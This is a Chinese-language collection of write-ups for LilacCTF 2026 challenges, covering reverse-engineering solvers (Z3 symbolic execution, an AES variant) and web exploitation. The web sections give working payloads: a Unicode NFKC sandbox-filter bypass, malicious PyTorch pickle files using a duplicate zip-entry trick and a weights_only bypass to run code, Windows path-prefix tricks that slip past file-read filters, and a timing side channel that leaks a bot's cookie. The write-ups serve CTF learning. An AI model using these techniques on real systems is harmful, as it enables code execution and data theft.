 
len
(
v
)

 
q
 
=
 
6
 
+
 
52
 
//
 
n

 
sum_
 
=
 
(
q
 
*
 
delta
)
 
&
 
0xFFFFFFFF

 
y
 
=
 
v
[
0
]

 
while
 
sum_
 
!=
 
0
:

 
e
 
=
 
(
sum_
 
>>
 
2
)
 
&
 
3

 
for
 
p
 
in
 
range
(
n
 
-
 
1
,
 
0
,
 
-
1
):

 
z
 
=
 
v
[
p
 
-
 
1
]

 
y
 
=
 
v
[
p
]
 
=
 
(
v
[
p
]
 
-
 
mx
(
y
,
 
z
,
 
sum_
,
 
k
,
 
p
,
 
e
))
 
&
 
0xFFFFFFFF

 
z
 
=
 
v
[
n
 
-
 
1
]

 
y
 
=
 
v
[
0
]
 
=
 
(
v
[
0
]
 
-
 
mx
(
y
,
 
z
,
 
sum_
,
 
k
,
 
0
,
 
e
))
 
&
 
0xFFFFFFFF

 
sum_
 
=
 
(
sum_
 
-
 
delta
)
 
&
 
0xFFFFFFFF

 
return
 
v
```

来源：主： 部分writeup/RE_ezPython.md ；补： re/ezPython/ezPython.md 、 re/ezPython/solve.py 、 re/ezPython/pyinstxtractor.py

### m

题目概览： chall.py 是超长的 λ 表达式与组合子结构，对输入 bytes 做位级运算并输出正确或失败。静态硬逆基本不可行，必须把执行过程符号化。

#### 整体策略

把每个输入字节建模为 Z3 bit-vector
解析 chall.py 的 AST，把 λ 表达式按解释器语义求值，但在遇到位运算与条件分支时生成约束而不是枚举
最终得到一个可求解的约束集合，求出满足条件的输入

#### 仓库实现要点

re/m/solve.py 是高性能版本，核心是把求值过程做成可缓存的抽象机
通过 closure 与 apply 的缓存减少重复展开，并对 choice 分支做惰性展开与合并
维护步数与内存上限，必要时主动清理缓存与触发 GC，避免在超深树上爆栈或耗尽内存 re/m/solve_z3.py 是更直接的实现，便于理解语义与约束构造，但对递归深度与缓存更敏感

#### 求解细节

中间表达式大量使用移位与按位与，可直接映射到 Z3 bit-vector 运算
对布尔分支用 If 结构表达，使两条路径在求解器层面合并而不是暴力分支
最终解出的输入可再回灌到 chall.py 的原逻辑中验证输出为正确

#### 校验点

若求解时间过长，优先调整缓存上限与进度输出，确认是否出现重复子树导致的指数展开
解出候选后建议做全量回放验证，避免只满足局部约束

求解输出再拼回 bytes 的片段如下。

| 1 2 3 |

```
1

2

3
```

| m = s . model () bs = bytes ( int ( m [ b ] . as_long ()) for b in flag_bytes ) inner = bs . decode ( 'ascii' , errors = 'replace' ) |

```
m
 
=
 
s
.
model
()

bs
 
=
 
bytes
(
int
(
m
[
b
]
.
as_long
())
 
for
 
b
 
in
 
flag_bytes
)

inner
 
=
 
bs
.
decode
(
'ascii'
,
 
errors
=
'replace'
)
```

来源： re/m/chall.py 、 re/m/solve.py 、 re/m/solve_z3.py

### c++++

题目概览：材料描述为对称加密类题，主体是 AES 变体，关键是还原轮函数与密钥使用方式并写出对应的逆过程。

#### 快速识别 AES 血缘

二进制中存在 256 byte S-box 与逆 S-box
同时存在 256 乘 4 的 T-table 风格表，用于把替换与列混合合并
加密流程以 16 bytes 为一块处理，输入输出都按 16 bytes 对齐
这些表项建议用脚本从二进制数据段直接抽取，避免手抄造成误差
先对照 AES 标准 S-box 与常见 T 表形态确认方向，再进入轮函数细化
表正确后再写逆过程，能显著降低端序与索引错位导致的返工成本

#### 关键函数与入口定位

加密主逻辑在 sub_14007CA40 附近
调试时在该函数入口下断，可以抓到 state 初值与轮密钥区指针
进一步在轮密钥生成完成处下断，可一次性导出全部 round key

#### state 表示与端序陷阱

state 有时以 16 bytes 数组处理，有时拆成 4 个 32 bit word 处理
同一实现里混用 big-endian 与 little-endian 的 4 bytes 取值方式
复现脚本必须逐处对齐端序，否则会出现每轮都像对但最终不匹配的假象

4 bytes big-endian 转 32 bit，高位在前，用于部分查表前的取字节与拼字。
4 bytes little-endian 转 32 bit，低位在前，用于轮内的 key_list 取值与部分旋转。
16 bytes big-endian 视作整数，高位在前，用于打印与对照密文常量。

#### 轮结构概览

进入轮前先做一次 AddRoundKey
主体共有 16 轮
轮内对 state 的后 8 bytes 做滚动搬移，类似把一半 state 当作寄存器窗口
末轮的搬移规则与前 15 轮不同，属于常见的最后一轮特判
结束后再做一次 AddRoundKey

#### 轮内搬移规则细化

前 15 轮会把旧的 state 前 8 bytes 搬到 state 后 8 bytes
同时把计算出的新值写回 state 前 8 bytes，形成滚动窗口效果
最后一轮不再做前后 8 bytes 的互换，只更新 state 后 8 bytes
这一差异会影响解密实现的顺序，必须在逆过程中对齐处理

#### 旋转常量的落点

常量 8 用于预处理一个 4 bytes 分量，影响 v8 的非线性混合输入。
常量 5 用于对 v10 的旋转，影响 v10 的位扩散与逆向顺序。
常量 27 用于对 v9 的旋转，影响 v9 的位扩散与逆向顺序。

#### 轮内混合函数 fun 的作用

fun 以 state 的前 4 bytes 为输入，输出 32 bit 值 v7
fun 还会对另一个 4 bytes 分量做一次预处理后再调用，得到 v8
v7 与 v8 共同驱动对两个 32 bit 分量的更新，形成非线性混合

#### fun 的组成特征

内部做多次 sbox 与 rsbox 级联
级联结果再进入 T-table 查表，并分四段异或合成一个 32 bit 值
fun 内部还混入两组 4 bytes 常量 key1 与 key2，起到额外白化作用
key1 的常量字节为 0x12 0x1d 0x08 0x11
key2 的常量字节为 0x09 0x67 0x65 0x15
fun 的四次查表还会叠加 0x000 0x100 0x200 0x300 的基址偏移
这组偏移对应四张 T 表的分段布局，与 AES 的 T0 T1 T2 T3 组织方式一致
第二项与第四项使用 rsbox 级联作为输入，第一项与第三项使用 sbox 级联作为输入
因此逆过程里不能简单套标准 AES 的逆表，必须逐项按原实现写回

#### 每轮更新的核心算式摘要

v7 来自 fun 输出，由 state 前 4 bytes 决定。
v8 来自 fun 输出，由另一个 4 bytes 分量预处理后决定。
v9 来自 state 后 8 bytes，结合 v7 v8 与子密钥做更新后再旋转。
v10 来自 state 后 8 bytes，结合 v7 与两倍 v8 与子密钥做更新后逆向旋转。

#### 密钥材料的形态

原文脚本里 key 是一段很长的 byte 列表
每 16 bytes 切一段形成 round key 列表
同时每 4 bytes 切一段并按 little-endian 解释为 32 bit word，形成 key_list
每轮会从 key_list 中取两个连续 word 参与 v9 v10 更新
这两个 word 的索引为 2乘轮编号加 8 与 2乘轮编号加 9
也就是说 key_list 的前 8 个 word 对应轮前与轮后两次 AddRoundKey
从第 0 轮开始，轮内更新使用的是 key_list 的第 8 到第 39 个 word
若解密过程只差少量字节，优先检查这一段索引是否整体错位

#### 分块处理与输出形态

实现以 16 bytes 为块处理
原始材料给出的密文长度为 32 bytes，对应两块解密
解密后两块拼接得到完整明文串
明文通常可直接按 ASCII 解码，若出现乱码优先回查端序与末轮特判

#### 解密逆过程的实现要点

解密前先做末尾 AddRoundKey 的逆，也就是 XOR 同一轮密钥
轮顺序从 15 到 0 逆序执行
先按轮搬移规则逆回 state 位置，再还原 v9 v10 的取值
把 v9 的旋转与 v10 的旋转按相反方向还原
将轮内的异或与加法按逆序撤销，子密钥使用顺序与加密一致但方向相反
完成 16 轮后再撤销最初的 AddRoundKey

#### 如何从调试中拿到 key

优先在轮密钥数组就绪后下断，直接导出整段 key bytes
若轮密钥是运行时生成，可追踪首次 AddRoundKey 读内存位置，定位 key 缓冲区
导出后先验证加密一轮的中间 state 与脚本一致，确认端序与轮编号没有错位

#### 复验闭环

用二进制里固定的 ciphertext 常量做输入
解密得到的明文应为可见 ASCII 串，并符合题面要求格式
将明文再走加密流程，应能回到原 ciphertext 常量，作为最终一致性验证

#### 排障清单

若只差少量字节，优先检查 4 bytes 取值的端序选择
若每轮中间值完全跑偏，优先检查轮内搬移规则是否对齐末轮特判
若解密能输出但加密回不去，优先检查子密钥索引是否与轮编号一致
若输出包含不可见字符，优先检查最后一次 AddRoundKey 是否撤销正确

#### 脱敏说明

原始材料包含真实 flag 与明文输出
本文仅保留可迁移的逆向路径与复验方法，提交内容以 LilacCTF{...} 占位

脚本里 round_f 的核心实现如下。

| 1 2 3 4 5 6 |

```
1

2

3

4

5

6
```

| def round_f ( s0 , s1 , s2 , s3 , k1 , k2 ): t0 = T0 [ rsbox [ sbox [ s0 ] ^ k1 [ 0 ]] ^ k2 [ 0 ]] t1 = T1 [ rsbox [ rsbox [ s1 ] ^ k1 [ 1 ]] ^ k2 [ 1 ] + 0x100 ] t2 = T2 [ sbox [ sbox [ s2 ] ^ k1 [ 2 ]] ^ k2 [ 2 ] + 0x200 ] t3 = T3 [ sbox [ rsbox [ s3 ] ^ k1 [ 3 ]] ^ k2 [ 3 ] + 0x300 ] return t0 ^ t1 ^ t2 ^ t3 |

```
def
 
round_f
(
s0
,
 
s1
,
 
s2
,
 
s3
,
 
k1
,
 
k2
):

 
t0
 
=
 
T0
[
rsbox
[
sbox
[
s0
]
 
^
 
k1
[
0
]]
 
^
 
k2
[
0
]]

 
t1
 
=
 
T1
[
rsbox
[
rsbox
[
s1
]
 
^
 
k1
[
1
]]
 
^
 
k2
[
1
]
 
+
 
0x100
]

 
t2
 
=
 
T2
[
sbox
[
sbox
[
s2
]
 
^
 
k1
[
2
]]
 
^
 
k2
[
2
]
 
+
 
0x200
]

 
t3
 
=
 
T3
[
sbox
[
rsbox
[
s3
]
 
^
 
k1
[
3
]]
 
^
 
k2
[
3
]
 
+
 
0x300
]

 
return
 
t0
 
^
 
t1
 
^
 
t2
 
^
 
t3
```

来源： 部分writeup/LilacCTF2026 writeup by Arr3stY0u.md

## Web

这一组以输入过滤，路径规则，序列化为主。整理版强调入口与绕过点，并把关键限制写成可复验步骤。

### CheckIn

题目概览：网页端执行 Python 3.13 代码，但对输入做了极强过滤。目标不是拿 RCE，而是把后端的全局状态列表从假改成真，从而触发成功分支输出。

#### 入口与回显

前端把代码原样发到后端接口，后端执行后返回文本回显
回显中会出现 FORBIDDEN 提示，用于反推过滤器的具体规则

#### 过滤器结构化整理

ASCII 字母数字直接封死
大量符号不允许，只剩极少数语法资源可用
关键字黑名单存在，哪怕绕过 ASCII，也会在语义层面拦截危险词
长度按字节计数，Unicode 字符成本更高，payload 必须极短

#### 回显文案与分层判断

出现 No numbers or alphas 时，说明是最外层的 ASCII 扫描
出现 Incorrect symbol detected 时，说明被符号白名单拦截
出现 Keywords detected 时，说明输入通过了前两层，但被语义关键词拦截
出现 Input too long 时，说明需要继续压缩字符与表达式结构

#### 过滤器分层对照

字符集扫描回显 FORBIDDEN: No numbers or alphas，含义是命中 ASCII 字母数字禁用，下一步改用 Unicode 标识符与兼容字符。
符号白名单回显 FORBIDDEN: Incorrect symbol detected，含义是语法符号被限制，下一步只使用允许的少量符号组合表达式。
关键字拦截回显 FORBIDDEN: Keywords detected，含义是危险词被语义层过滤，下一步不直接写变量名与危险内置名。
长度限制回显 FORBIDDEN: Input too long，含义是以字节计数超限，下一步用更短兼容字符压缩关键单词。

#### 核心绕过点 Unicode 标识符与 NFKC

Python 标识符允许 Unicode
多个兼容字符在 NFKC 归一化后等价于 ASCII 字母
因此可以在输入中不出现 ASCII，但仍然让解释器识别出内置函数名
为了节省字节，实际 payload 会混用全角字母与更短的兼容字符

#### 兼容字符压缩表

ª NFKC 后等价 a，常用于压缩内置函数名里的 a。 º NFKC 后等价 o，常用于压缩内置函数名里的 o。 ʳ NFKC 后等价 r，常用于压缩内置函数名里的 r。 ſ NFKC 后等价 s，常用于压缩内置函数名里的 s。 ˣ NFKC 后等价 x，常用于压缩内置函数名里的 x。 ˡ NFKC 后等价 l，常用于压缩内置函数名里的 l。

#### 长度压缩的具体技巧

全角字母通常更占字节，适合用在不敏感位置
对频繁出现的字母可换成兼容字符，使 NFKC 后等价但字节更省
这一技巧的目标不是隐藏语义，而是把可用语义塞进极短输入上限

#### payload 结构化构造流程

先选定要调用的内置名集合，例如 vars dir min append pop
用全角字母与兼容字符组合出这些名字的 Unicode 版本，保证 NFKC 后仍等价
用 dir 获取当前作用域可见名字列表
用 min 取得字典序最小名字，把字符串问题转成索引问题
用 vars 加 get 拿到该名字对应的对象引用，目标是全局 status 列表
用 pop 取出列表内的假值，再用按位取反得到真值
用 append 把真值放回去，让 status 的首项为真

#### 长度与稳定性要点

长度限制按 UTF-8 字节计数，压缩单词的目标是降低关键字母的字节成本
兼容字符比全角更省字节，适合替换高频字母
若发现 min 返回值不稳定，优先用名字列表排序后取首项，或改为取最短名字以减少环境差异影响

#### 不用字符串拿到 status 的方法

不能写引号与字符串字面量，也不能直接写出被拦截的变量名
利用自省函数列出当前作用域可见名字，再用字典序最小的那一个定位到目标变量
结合 vars 的字典接口，可以把名字映射回真实对象引用

#### 为什么字典序最小能稳定命中

该环境下可见名字集合很小，且 status 这类名字往往落在最小位置
只要能稳定取到同一个名字，就能把字符串问题转化为索引问题
若本地复现发现最小值变化，可改为取列表首项或按长度最短策略做同类选择

#### 把 status 变真且不使用数字

从列表里弹出原本的假值
对该值做按位取反得到真值
再把真值追加回列表，从而让 status 的第一个元素为真
后端检测到该条件后进入成功分支输出 flag

#### 真假转换的关键点

pop 取出 False，得到类似 0 的值，仍为假。
按位取反对 0 取反，得到类似 -1 的值，变为真。
append 写回列表，使 status 首项变真，从而触发成功分支。

#### 复现方式

实际可用的短 payload 已写入 web/CheckIn/solve_checkin.py 脚本会自动请求接口并解析成功回显
建议先打印 NFKC 归一化后的 payload 以便核对语义与长度
若遇到偶发超时，调大重试次数并只采纳明确成功回显的样本

payload 的核心构造如下。

| 1 2 3 4 5 6 7 |

```
1

2

3

4

5

6

7
```

| base = 'vars().get(min(dir())).append(~vars().get(min(dir())).pop())' def to_fullwidth_lower ( s ): table = { c : chr ( ord ( 'ａ' ) + ( ord ( c ) - ord ( 'a' ))) for c in 'abcdefghijklmnopqrstuvwxyz' } return '' . join ( table . get ( ch , ch ) for ch in s ) payload = to_fullwidth_lower ( base ) |

```
base
 
=
 
'vars().get(min(dir())).append(~vars().get(min(dir())).pop())'

def
 
to_fullwidth_lower
(
s
):

 
table
 
=
 
{
c
:
 
chr
(
ord
(
'ａ'
)
 
+
 
(
ord
(
c
)
 
-
 
ord
(
'a'
)))
 
for
 
c
 
in
 
'abcdefghijklmnopqrstuvwxyz'
}

 
return
 
''
.
join
(
table
.
get
(
ch
,
 
ch
)
 
for
 
ch
 
in
 
s
)

payload
 
=
 
to_fullwidth_lower
(
base
)
```

来源： web/CheckIn/CheckIn.md 、 web/CheckIn/solve_checkin.py

### Nailong

题目概览：目录内只有 .pth 与一张 224 x 224 的测试图，符合典型图像分类服务。核心风险点是 .pth 常由 torch.save 生成，加载侧若使用 torch.load 会反序列化 data.pkl ，其底层是 pickle，天然具备可执行性。

#### 附件形态与文件结构

除 legacy_empty.pth 外，其余 .pth 都是 zip 容器
zip 内存在一个同名目录前缀，里面包含 data.pkl 与若干元信息文件 data.pkl 是 pickle 字节流，决定加载时实际反序列化的对象 test.png 是 224 x 224 的 RGB 图，通常用于触发模型推理入口

zip 格式 pth 代表 safe.pth ，结构特征是前缀目录加 data.pkl ，语义上是标准 torch.save 产物。
旧式 pickle 代表 legacy_empty.pth ，结构特征是直接以 pickle 协议开头，用于测试服务端是否接受旧格式。
测试图片是 test.png ，尺寸 224 x 224，用于触发推理或上传链路。

#### pickle 在 torch.load 中为什么危险

pickle 支持以 GLOBAL 引用模块内的函数或类
再用 REDUCE 语义把函数与参数组合成一次调用
这类调用发生在反序列化阶段，往往早于任何业务逻辑校验

GLOBAL 用于引用一个可调用对象，风险是可指向高危函数。
REDUCE 用于调用可调用对象，风险是在加载时直接执行。

#### 目录样本给出的服务端防护推测

存在大量用于对比的 safe 与 evil 样本，说明服务端很可能做了上传前校验
多个 dup 与 dotdup 样本暗示校验器与加载器对 zip 条目名的处理存在差异
多个 lfb safe 样本暗示加载侧可能启用 weights_only 或其他限制，且作者尝试寻找绕过

#### 样本文件与用途对照

safe.pth 是基线文件， data.pkl 为最小空字典。 string_os.pth 用于探测弱过滤，仅包含危险字符串但不执行，用于测试是否做纯字符串黑名单。 evil1.pth 用于直接执行验证，使用 posix system 形态验证是否能执行命令。 evil2.pth 用于直接执行验证，使用 eval 形态验证是否能执行表达式。 dupdata.pth 用于重复条目顺序测试，先安全后危险，用于探测加载器取第一个还是最后一个。 dupdata_inv.pth 用于重复条目绕过样例，先危险后安全，用于绕过校验并让加载器执行危险条目。 bypass_test.pth 用于回显通道探测，执行后抛出固定异常文本，用于确认异常是否会被回显。 getflag.pth 是读文件结局 payload，执行后尝试读取多个常见路径并用异常带出内容。 payload_readflag.pth 是精简读文件 gadget，通过 pathlib 读 /flag 并利用类型转换报错带出内容。 test_lfb_safe.pth 用于 weights_only 绕过验证，借 torch.storage._load_from_bytes 触发二次 torch.load。 test_lfb_safe_p4.pth 同上但更通用，用 pickle 协议 4 直接携带 bytes，不依赖 codecs。

#### 绕过点一：zip 重复条目语义不一致

Python 的 zipfile 按文件名读取时会以最后一个同名条目为准
torch.load 使用内部 zip reader，实际更接近按出现顺序取第一个同名条目
若服务端先用 zipfile 校验 data.pkl 再调用 torch.load 加载，就会出现可控的不一致
典型绕过是把安全的 data.pkl 放在最后，让校验器看到安全版本
同时把可执行的 data.pkl 放在最前，让 torch.load 执行危险版本

zipfile 校验器按文件名读取时更接近取最后一个同名条目，因此可被安全条目欺骗。
torch.load 加载器更接近按出现顺序取第一个同名条目，因此仍会执行危险条目。

#### 目录内证据链

dupdata_inv.pth 体现了先危险后安全的布局 bypass_test.pth 进一步把危险条目改成抛出固定异常，用于验证绕过是否生效 getflag.pth 则把危险条目替换为读文件逻辑，属于结局 payload

#### 回显通道的推理

多个 payload 的共同策略是抛出异常并把结果放进异常文本
这暗示服务端在加载失败时会把异常信息回显到响应或日志接口 bypass_test.pth 的意义是先把异常文本固定为可识别字符串，确认回显路径存在

#### 结局方案一：重复 data.pkl 绕过校验后直接读文件

先上传 bypass_test.pth 观察是否出现固定异常文本
若出现，说明校验器被最后一个条目欺骗，而 torch.load 仍执行了第一个条目
随后上传 getflag.pth ，其第一个 data.pkl 会执行读文件逻辑并用异常带出内容
从回显里提取 LilacCTF{...} 占位格式内容作为提交

#### 结局方案二：若直接执行被限制，则使用更隐蔽的读文件 gadget

payload_readflag.pth 的 data.pkl 只依赖 pathlib 与 getattr
它构造对 /flag 的 read_text 调用并把结果送入 int 转换
若 /flag 内容不是纯数字，会触发类型转换错误，错误文本通常会包含原始内容片段
该 gadget 避开了 os 与 posix 与 system 与 exec 等明显敏感词，适合对抗弱黑名单

#### 绕过点二：weights_only 场景下的二次加载

torch.storage._load_from_bytes 的实现会再次调用 torch.load，并把 weights_only 设置为 False
如果外层加载启用 weights_only，很多直接 gadget 会被禁止
但 _load_from_bytes 往往在 allowlist 中，因为它属于 storage 重建链路的一环
因此可以让外层 data.pkl 只调用 _load_from_bytes ，把真正的危险 pickle 放进内层 bytes

外层 torch.load 可能启用 weights_only，会限制直接 gadget。 _load_from_bytes 内部会再次 torch.load 且关闭 weights_only，让内层 payload 获得完整 pickle 能力。

#### 目录内证据链

test_lfb_safe.pth 与 test_lfb_safe_p4.pth 的 data.pkl 都以 _load_from_bytes 为核心
两者携带的内层 bytes 是一个最小 torch archive，证明二次加载链路可触发
实战中把内层 archive 替换为 payload_readflag.pth 的 bytes 即可读文件并走异常回显

#### 排障与风险

若服务端不回显异常文本，需要转向写文件到可下载位置或利用时间侧信道
若服务端在解包阶段去重同名条目，重复 data.pkl 绕过会失效，需要改走 weights_only 绕过或其他不依赖重复条目的方案
若 flag 不在 /flag ，优先用 getflag.pth 的多路径探测思路，或先列目录再定位

构造重复 data.pkl 的最小片段如下。

| 1 2 3 4 5 6 7 8 9 10 11 12 |

```
1

 2

 3

 4

 5

 6

 7

 8

 9

10

11

12
```

| import io import zipfile safe_pkl = b ' \x80\x02 } \x00 .' evil_pkl = b ' \x80\x02 c__builtin__ \n exec \n q \x00 X \x1e\x00\x00\x00 raise Exception \n q \x01\x85 q \x02 Rq \x03 .' buf = io . BytesIO () with zipfile . ZipFile ( buf , 'w' ) as z : z . writestr ( 'good/data.pkl' , evil_pkl ) z . writestr ( 'good/data.pkl' , safe_pkl ) pth_bytes = buf . getvalue () |

```
import
 
io

import
 
zipfile

safe_pkl
 
=
 
b
'
\x80\x02
}
\x00
.'

evil_pkl
 
=
 
b
'
\x80\x02
c__builtin__
\n
exec
\n
q
\x00
X
\x1e\x00\x00\x00
raise Exception
\n
q
\x01\x85
q
\x02
Rq
\x03
.'

buf
 
=
 
io
.
BytesIO
()

with
 
zipfile
.
ZipFile
(
buf
,
 
'w'
)
 
as
 
z
:

 
z
.
writestr
(
'good/data.pkl'
,
 
evil_pkl
)

 
z
.
writestr
(
'good/data.pkl'
,
 
safe_pkl
)

pth_bytes
 
=
 
buf
.
getvalue
()
```

来源： web/Nailong/safe.pth 、 web/Nailong/string_os.pth 、 web/Nailong/evil1.pth 、 web/Nailong/evil2.pth 、 web/Nailong/dupdata.pth 、 web/Nailong/dupdata_inv.pth 、 web/Nailong/bypass_test.pth 、 web/Nailong/getflag.pth 、 web/Nailong/payload_readflag.pth 、 web/Nailong/test_lfb_safe.pth 、 web/Nailong/test_lfb_safe_p4.pth 、 web/Nailong/test.png

### Path

题目概览：两阶段读文件题。第一阶段需要读到本地 token 文件，第二阶段用 token 调导出接口去读 SMB 共享中的备份文件。

#### 接口与参数

提示接口为 /api/info ，会在响应里描述两阶段目标
阶段一接口为 /api/diag/read ，参数为 path
阶段二接口为 /api/export/read ，参数为 token 与 path
两个接口都存在路径过滤，因此核心是构造能通过过滤但仍能被 Windows 路径解析接受的路径

#### 接口速览

提示阶段使用 /api/info ，无参数，返回 stage 描述与下一步指引。
Stage 1 使用 /api/diag/read ，关键参数是 path，成功信号是 JSON 含 token 字段。
Stage 2 使用 /api/export/read ，关键参数是 token 与 path，成功信号是 JSON 中 success 为真并返回 content。

#### 过滤规则与绕过目标

常规 Win32 路径与常规 UNC 路径都可能被黑名单命中
多个 NT namespace 前缀也可能被拦截，例如 \\?\UNC\ 与 \??\ 这类形态
材料确认存在一组组合前缀在部分环境下未被过滤，便于绕过 UNC 检测并命中 SMB 共享

#### 过滤对照

常规 UNC 形态如 \\<host>\share\file 常见被拦，通常直接命中 UNC 规则。
直写 UNC 前缀如 \\?\UNC\<host>\share\file 常见被拦，规则往往包含该前缀。
直写 NT 前缀如 \??\C:\path\file 常见被拦，规则常把它当作高危。
组合绕过候选如 \\?\GLOBALROOT\??\UNC\<host>\backup\flag.txt 在材料中记录可行，用组合规避简单前缀匹配。

#### 阶段一绕过 Win32 长路径前缀

目标文件位于 C:\token\access_key.txt 直接读会被过滤器拦截
使用 Win32 长路径前缀 \\?\ 后，路径会走另一套解析分支，从而绕过对常规前缀的拦截
读到 token 后接口会在 JSON 中返回该字段，作为第二阶段的凭据

#### 阶段一的复验步骤

先用普通 Win32 路径读一次，确认过滤确实存在且稳定拦截
再切到 \\?\ 前缀读同一目标，确认服务端解析分支发生变化
若拿到 token 字段，先记录长度与字符集，再进入第二阶段，避免把错误 token 带入后续

#### 阶段一的排障要点

若返回报错但不含内容，优先确认服务端是按 Win32 路径解析还是按 URL 路径解析
若过滤器按字符串前缀匹配，长路径前缀往往能打破规则命中
若过滤器做了规范化，可能需要在大小写与分隔符细节上做多组候选

#### 阶段二路径布局与候选策略

第二阶段核心仍然是 path 绕过过滤并被 Windows 路径解析接受
仓库里同时出现两类可行候选，说明不同实例或不同部署可能有差异

本地 backup 路径候选如 C:\backup\flag.txt ，绕过点多来自点路径与尾随点等边界处理差异，适用于过滤较弱且本地存在 backup 目录。
UNC 共享路径候选如 \\?\GLOBALROOT\??\UNC\<host>\backup\flag.txt ，绕过点来自组合前缀规避 UNC 与 NT namespace 黑名单，适用于备份文件在共享目录或容器内共享挂载。

#### 本地候选路径的试探方式

web/Path/solve_path.py 默认先尝试一组本地候选
候选包含多种变体，例如加入点目录，尾随点，以及常见子目录层级
若某一条命中，接口会返回 success 为真并在 content 字段给出可提交内容

#### 本地候选清单的结构化解释

标准路径如 C:\backup\flag.txt ，验证点是文件直接存在且未被过滤。
点目录如 C:\backup\.\flag.txt ，验证点是规范化差异与过滤遗漏。
尾随点如 C:\backup\flag.txt. ，验证点是 Win32 末尾点处理差异。
目录层级如 C:\backup\latest\flag.txt ，验证点是备份目录的常见层级习惯。

#### UNC 共享候选的绕过解释

常见 UNC 写法与多个 NT namespace 前缀会被过滤器直接拦截
材料里确认 \\?\GLOBALROOT\??\UNC\ 这一组合可能未被命中规则
GLOBALROOT 的效果是把解析起点切到对象管理器视角的根，再显式落回 UNC 设备映射
若目标环境对该组合加固，可回退到本地候选或继续枚举其他设备名入口

#### URL 编码与实现细节

由于反斜杠与冒号需要在查询串里安全传输，path 参数必须做 URL 编码 web/Path/solve_path.py 使用 urllib 的 urlencode 并把 :\\ 设为 safe 字符，保证关键分隔符不会被错误转义
脚本同时保留了多组候选路径，便于在不同部署下快速试探备份目录层级

#### 阶段二的复验步骤

使用阶段一拿到的 token 调用阶段二接口
先用本地候选路径跑通一条闭环，确认 success 与 content 的 JSON 结构
若本地候选全部失败，再切到 UNC 绕过候选并逐个试探 host 与共享路径层级
每次只改动一处路径形态，避免同时改动导致无法定位失败原因

#### 复现方式

python3 web/Path/solve_path.py --base-url <base>

请求封装的核心片段如下。

| 1 2 3 4 5 6 7 8 9 10 11 12 13 14 15 16 |

```
1

 2

 3

 4

 5

 6

 7

 8

 9

10

11

12

13

14

15

16
```

| URLENCODE_SAFE = ': \\ ' def get_stage2_token ( base_url ): return http_get_json ( base_url . rstrip ( '/' ) + '/api/diag/read' , { 'path' : r ' \\ ?\C:\token\access_key.txt' } )[ 'token' ] def export_read ( base_url , token , path ): return http_get_json ( base_url . rstrip ( '/' ) + '/api/export/read' , { 'token' : token , 'path' : path } ) token = get_stage2_token ( BASE_URL ) status = export_read ( BASE_URL , token , r 'C:\backup\flag.txt' ) |

```
URLENCODE_SAFE
 
=
 
':
\\
'

def
 
get_stage2_token
(
base_url
):

 
return
 
http_get_json
(

 
base_url
.
rstrip
(
'/'
)
 
+
 
'/api/diag/read'
,

 
{
'path'
:
 
r
'
\\
?\C:\token\access_key.txt'
}

 
)[
'token'
]

def
 
export_read
(
base_url
,
 
token
,
 
path
):

 
return
 
http_get_json
(

 
base_url
.
rstrip
(
'/'
)
 
+
 
'/api/export/read'
,

 
{
'token'
:
 
token
,
 
'path'
:
 
path
}

 
)

token
 
=
 
get_stage2_token
(
BASE_URL
)

status
 
=
 
export_read
(
BASE_URL
,
 
token
,
 
r
'C:\backup\flag.txt'
)
```

来源：主： 部分writeup/LilacCTF 2026-Path.docx ；补： web/Path/solve_path.py

### Playground

题目是 bot 在浏览器里执行 Skulpt。
flag 在 bot 的 cookie 中。
页面内容与 stdout 不回传。
因此只能用响应耗时做盲回传。
多实例轮询能缓解崩溃与抖动。

#### 题目拆解

我按可验证的里程碑推进。
先保证能稳定拿到 visited 样本。
再证明注入链能在浏览器侧执行。
然后把 cookie 中的 LilacCTF{...} 写入 DOM。
最后用 timing oracle 逐位恢复字符串。

#### 接口与可观测量

交互入口是 /api/share 。
请求体是 JSON。
核心字段是 code。
服务端会让 bot 打开 share 页面并运行 code。

你能观测到的只有三类信息。
HTTP 状态码。
响应 body 的提示文本。
以及请求耗时。

stdout 与 console 不回传。
所以不能用打印做数据通道。
有效样本只采纳 visited。
crashed 与超时都直接丢弃。

#### 测时发包

先手工把测时通道跑通。
再进入自动化脚本。
这样脚本出问题时更好分层定位。

HTTP 状态码只做粗过滤。
body 只采纳 visited。
crashed 不参与快慢判定。
请求耗时要看分布与中位数。
只看单次值很容易被噪声带偏。

示例命令用 <base> 占位。
避免把实例地址写进整理版文档。

| 1 2 3 4 |

```
1

2

3

4
```

| BASE = <base> curl -sS -i -X POST " $BASE /api/share" -H 'Content-Type: application/json' --data-binary '{"code":"pass"}' curl -sS -o /dev/null -w '%{http_code} %{time_total} %{size_download}\n' -X POST " $BASE /api/share" -H 'Content-Type: application/json' --data-binary '{"code":"pass"}' curl -sS -o /dev/null -w '%{http_code} %{time_total} %{size_download}\n' -X POST " $BASE /api/share" -H 'Content-Type: application/json' --data-binary '{"code":"i=0\nwhile i<5000000:\n i=i+1\n"}' |

```
BASE
=
<base>

curl -sS -i -X POST 
"
$BASE
/api/share"
 -H 
'Content-Type: application/json'
 --data-binary 
'{"code":"pass"}'

curl -sS -o /dev/null -w 
'%{http_code} %{time_total} %{size_download}\n'
 -X POST 
"
$BASE
/api/share"
 -H 
'Content-Type: application/json'
 --data-binary 
'{"code":"pass"}'

curl -sS -o /dev/null -w 
'%{http_code} %{time_total} %{size_download}\n'
 -X POST 
"
$BASE
/api/share"
 -H 
'Content-Type: application/json'
 --data-binary 
'{"code":"i=0\nwhile i<5000000:\n i=i+1\n"}'
```

判定时只比较 visited 样本的耗时分布。
先跑短代码得到 baseline。
再跑延迟循环得到 delay。
两组中位数差值越大。
后续二分越稳。

#### 样本过滤与实例抖动

本题最容易踩的坑是把崩溃当快分支。
所以必须把样本过滤写死。

baseline 与 delay 都只统计 visited。
crashed 通常更快且波动大。
timeout 与断开受网络影响更重。
这两类都直接丢弃。

如果 baseline 与 delay 分布重叠太多。
优先增大 delay-iters。
其次提高 samples。
visited 太少就换实例。
max-time 用来强制止损。

#### 关键证据与前置确认

这题的代码不在服务端执行。
share 页面在浏览器侧跑 Skulpt。
这一点从 web/Playground/bundle.js 就能直接确认。

入口是 importMainWithBody 。
bot 触发点是 /api/share 。
import 有白名单。
并且 jseval 被置空。
所以不能走经典的 Python 直通 JS。

复现时我只确认四件事。
visited 样本是否够多。
注入链是否能让页面变慢。
DOM as file 是否能读到固定字符串。
以及 bootstrap 是否每轮都能写入。

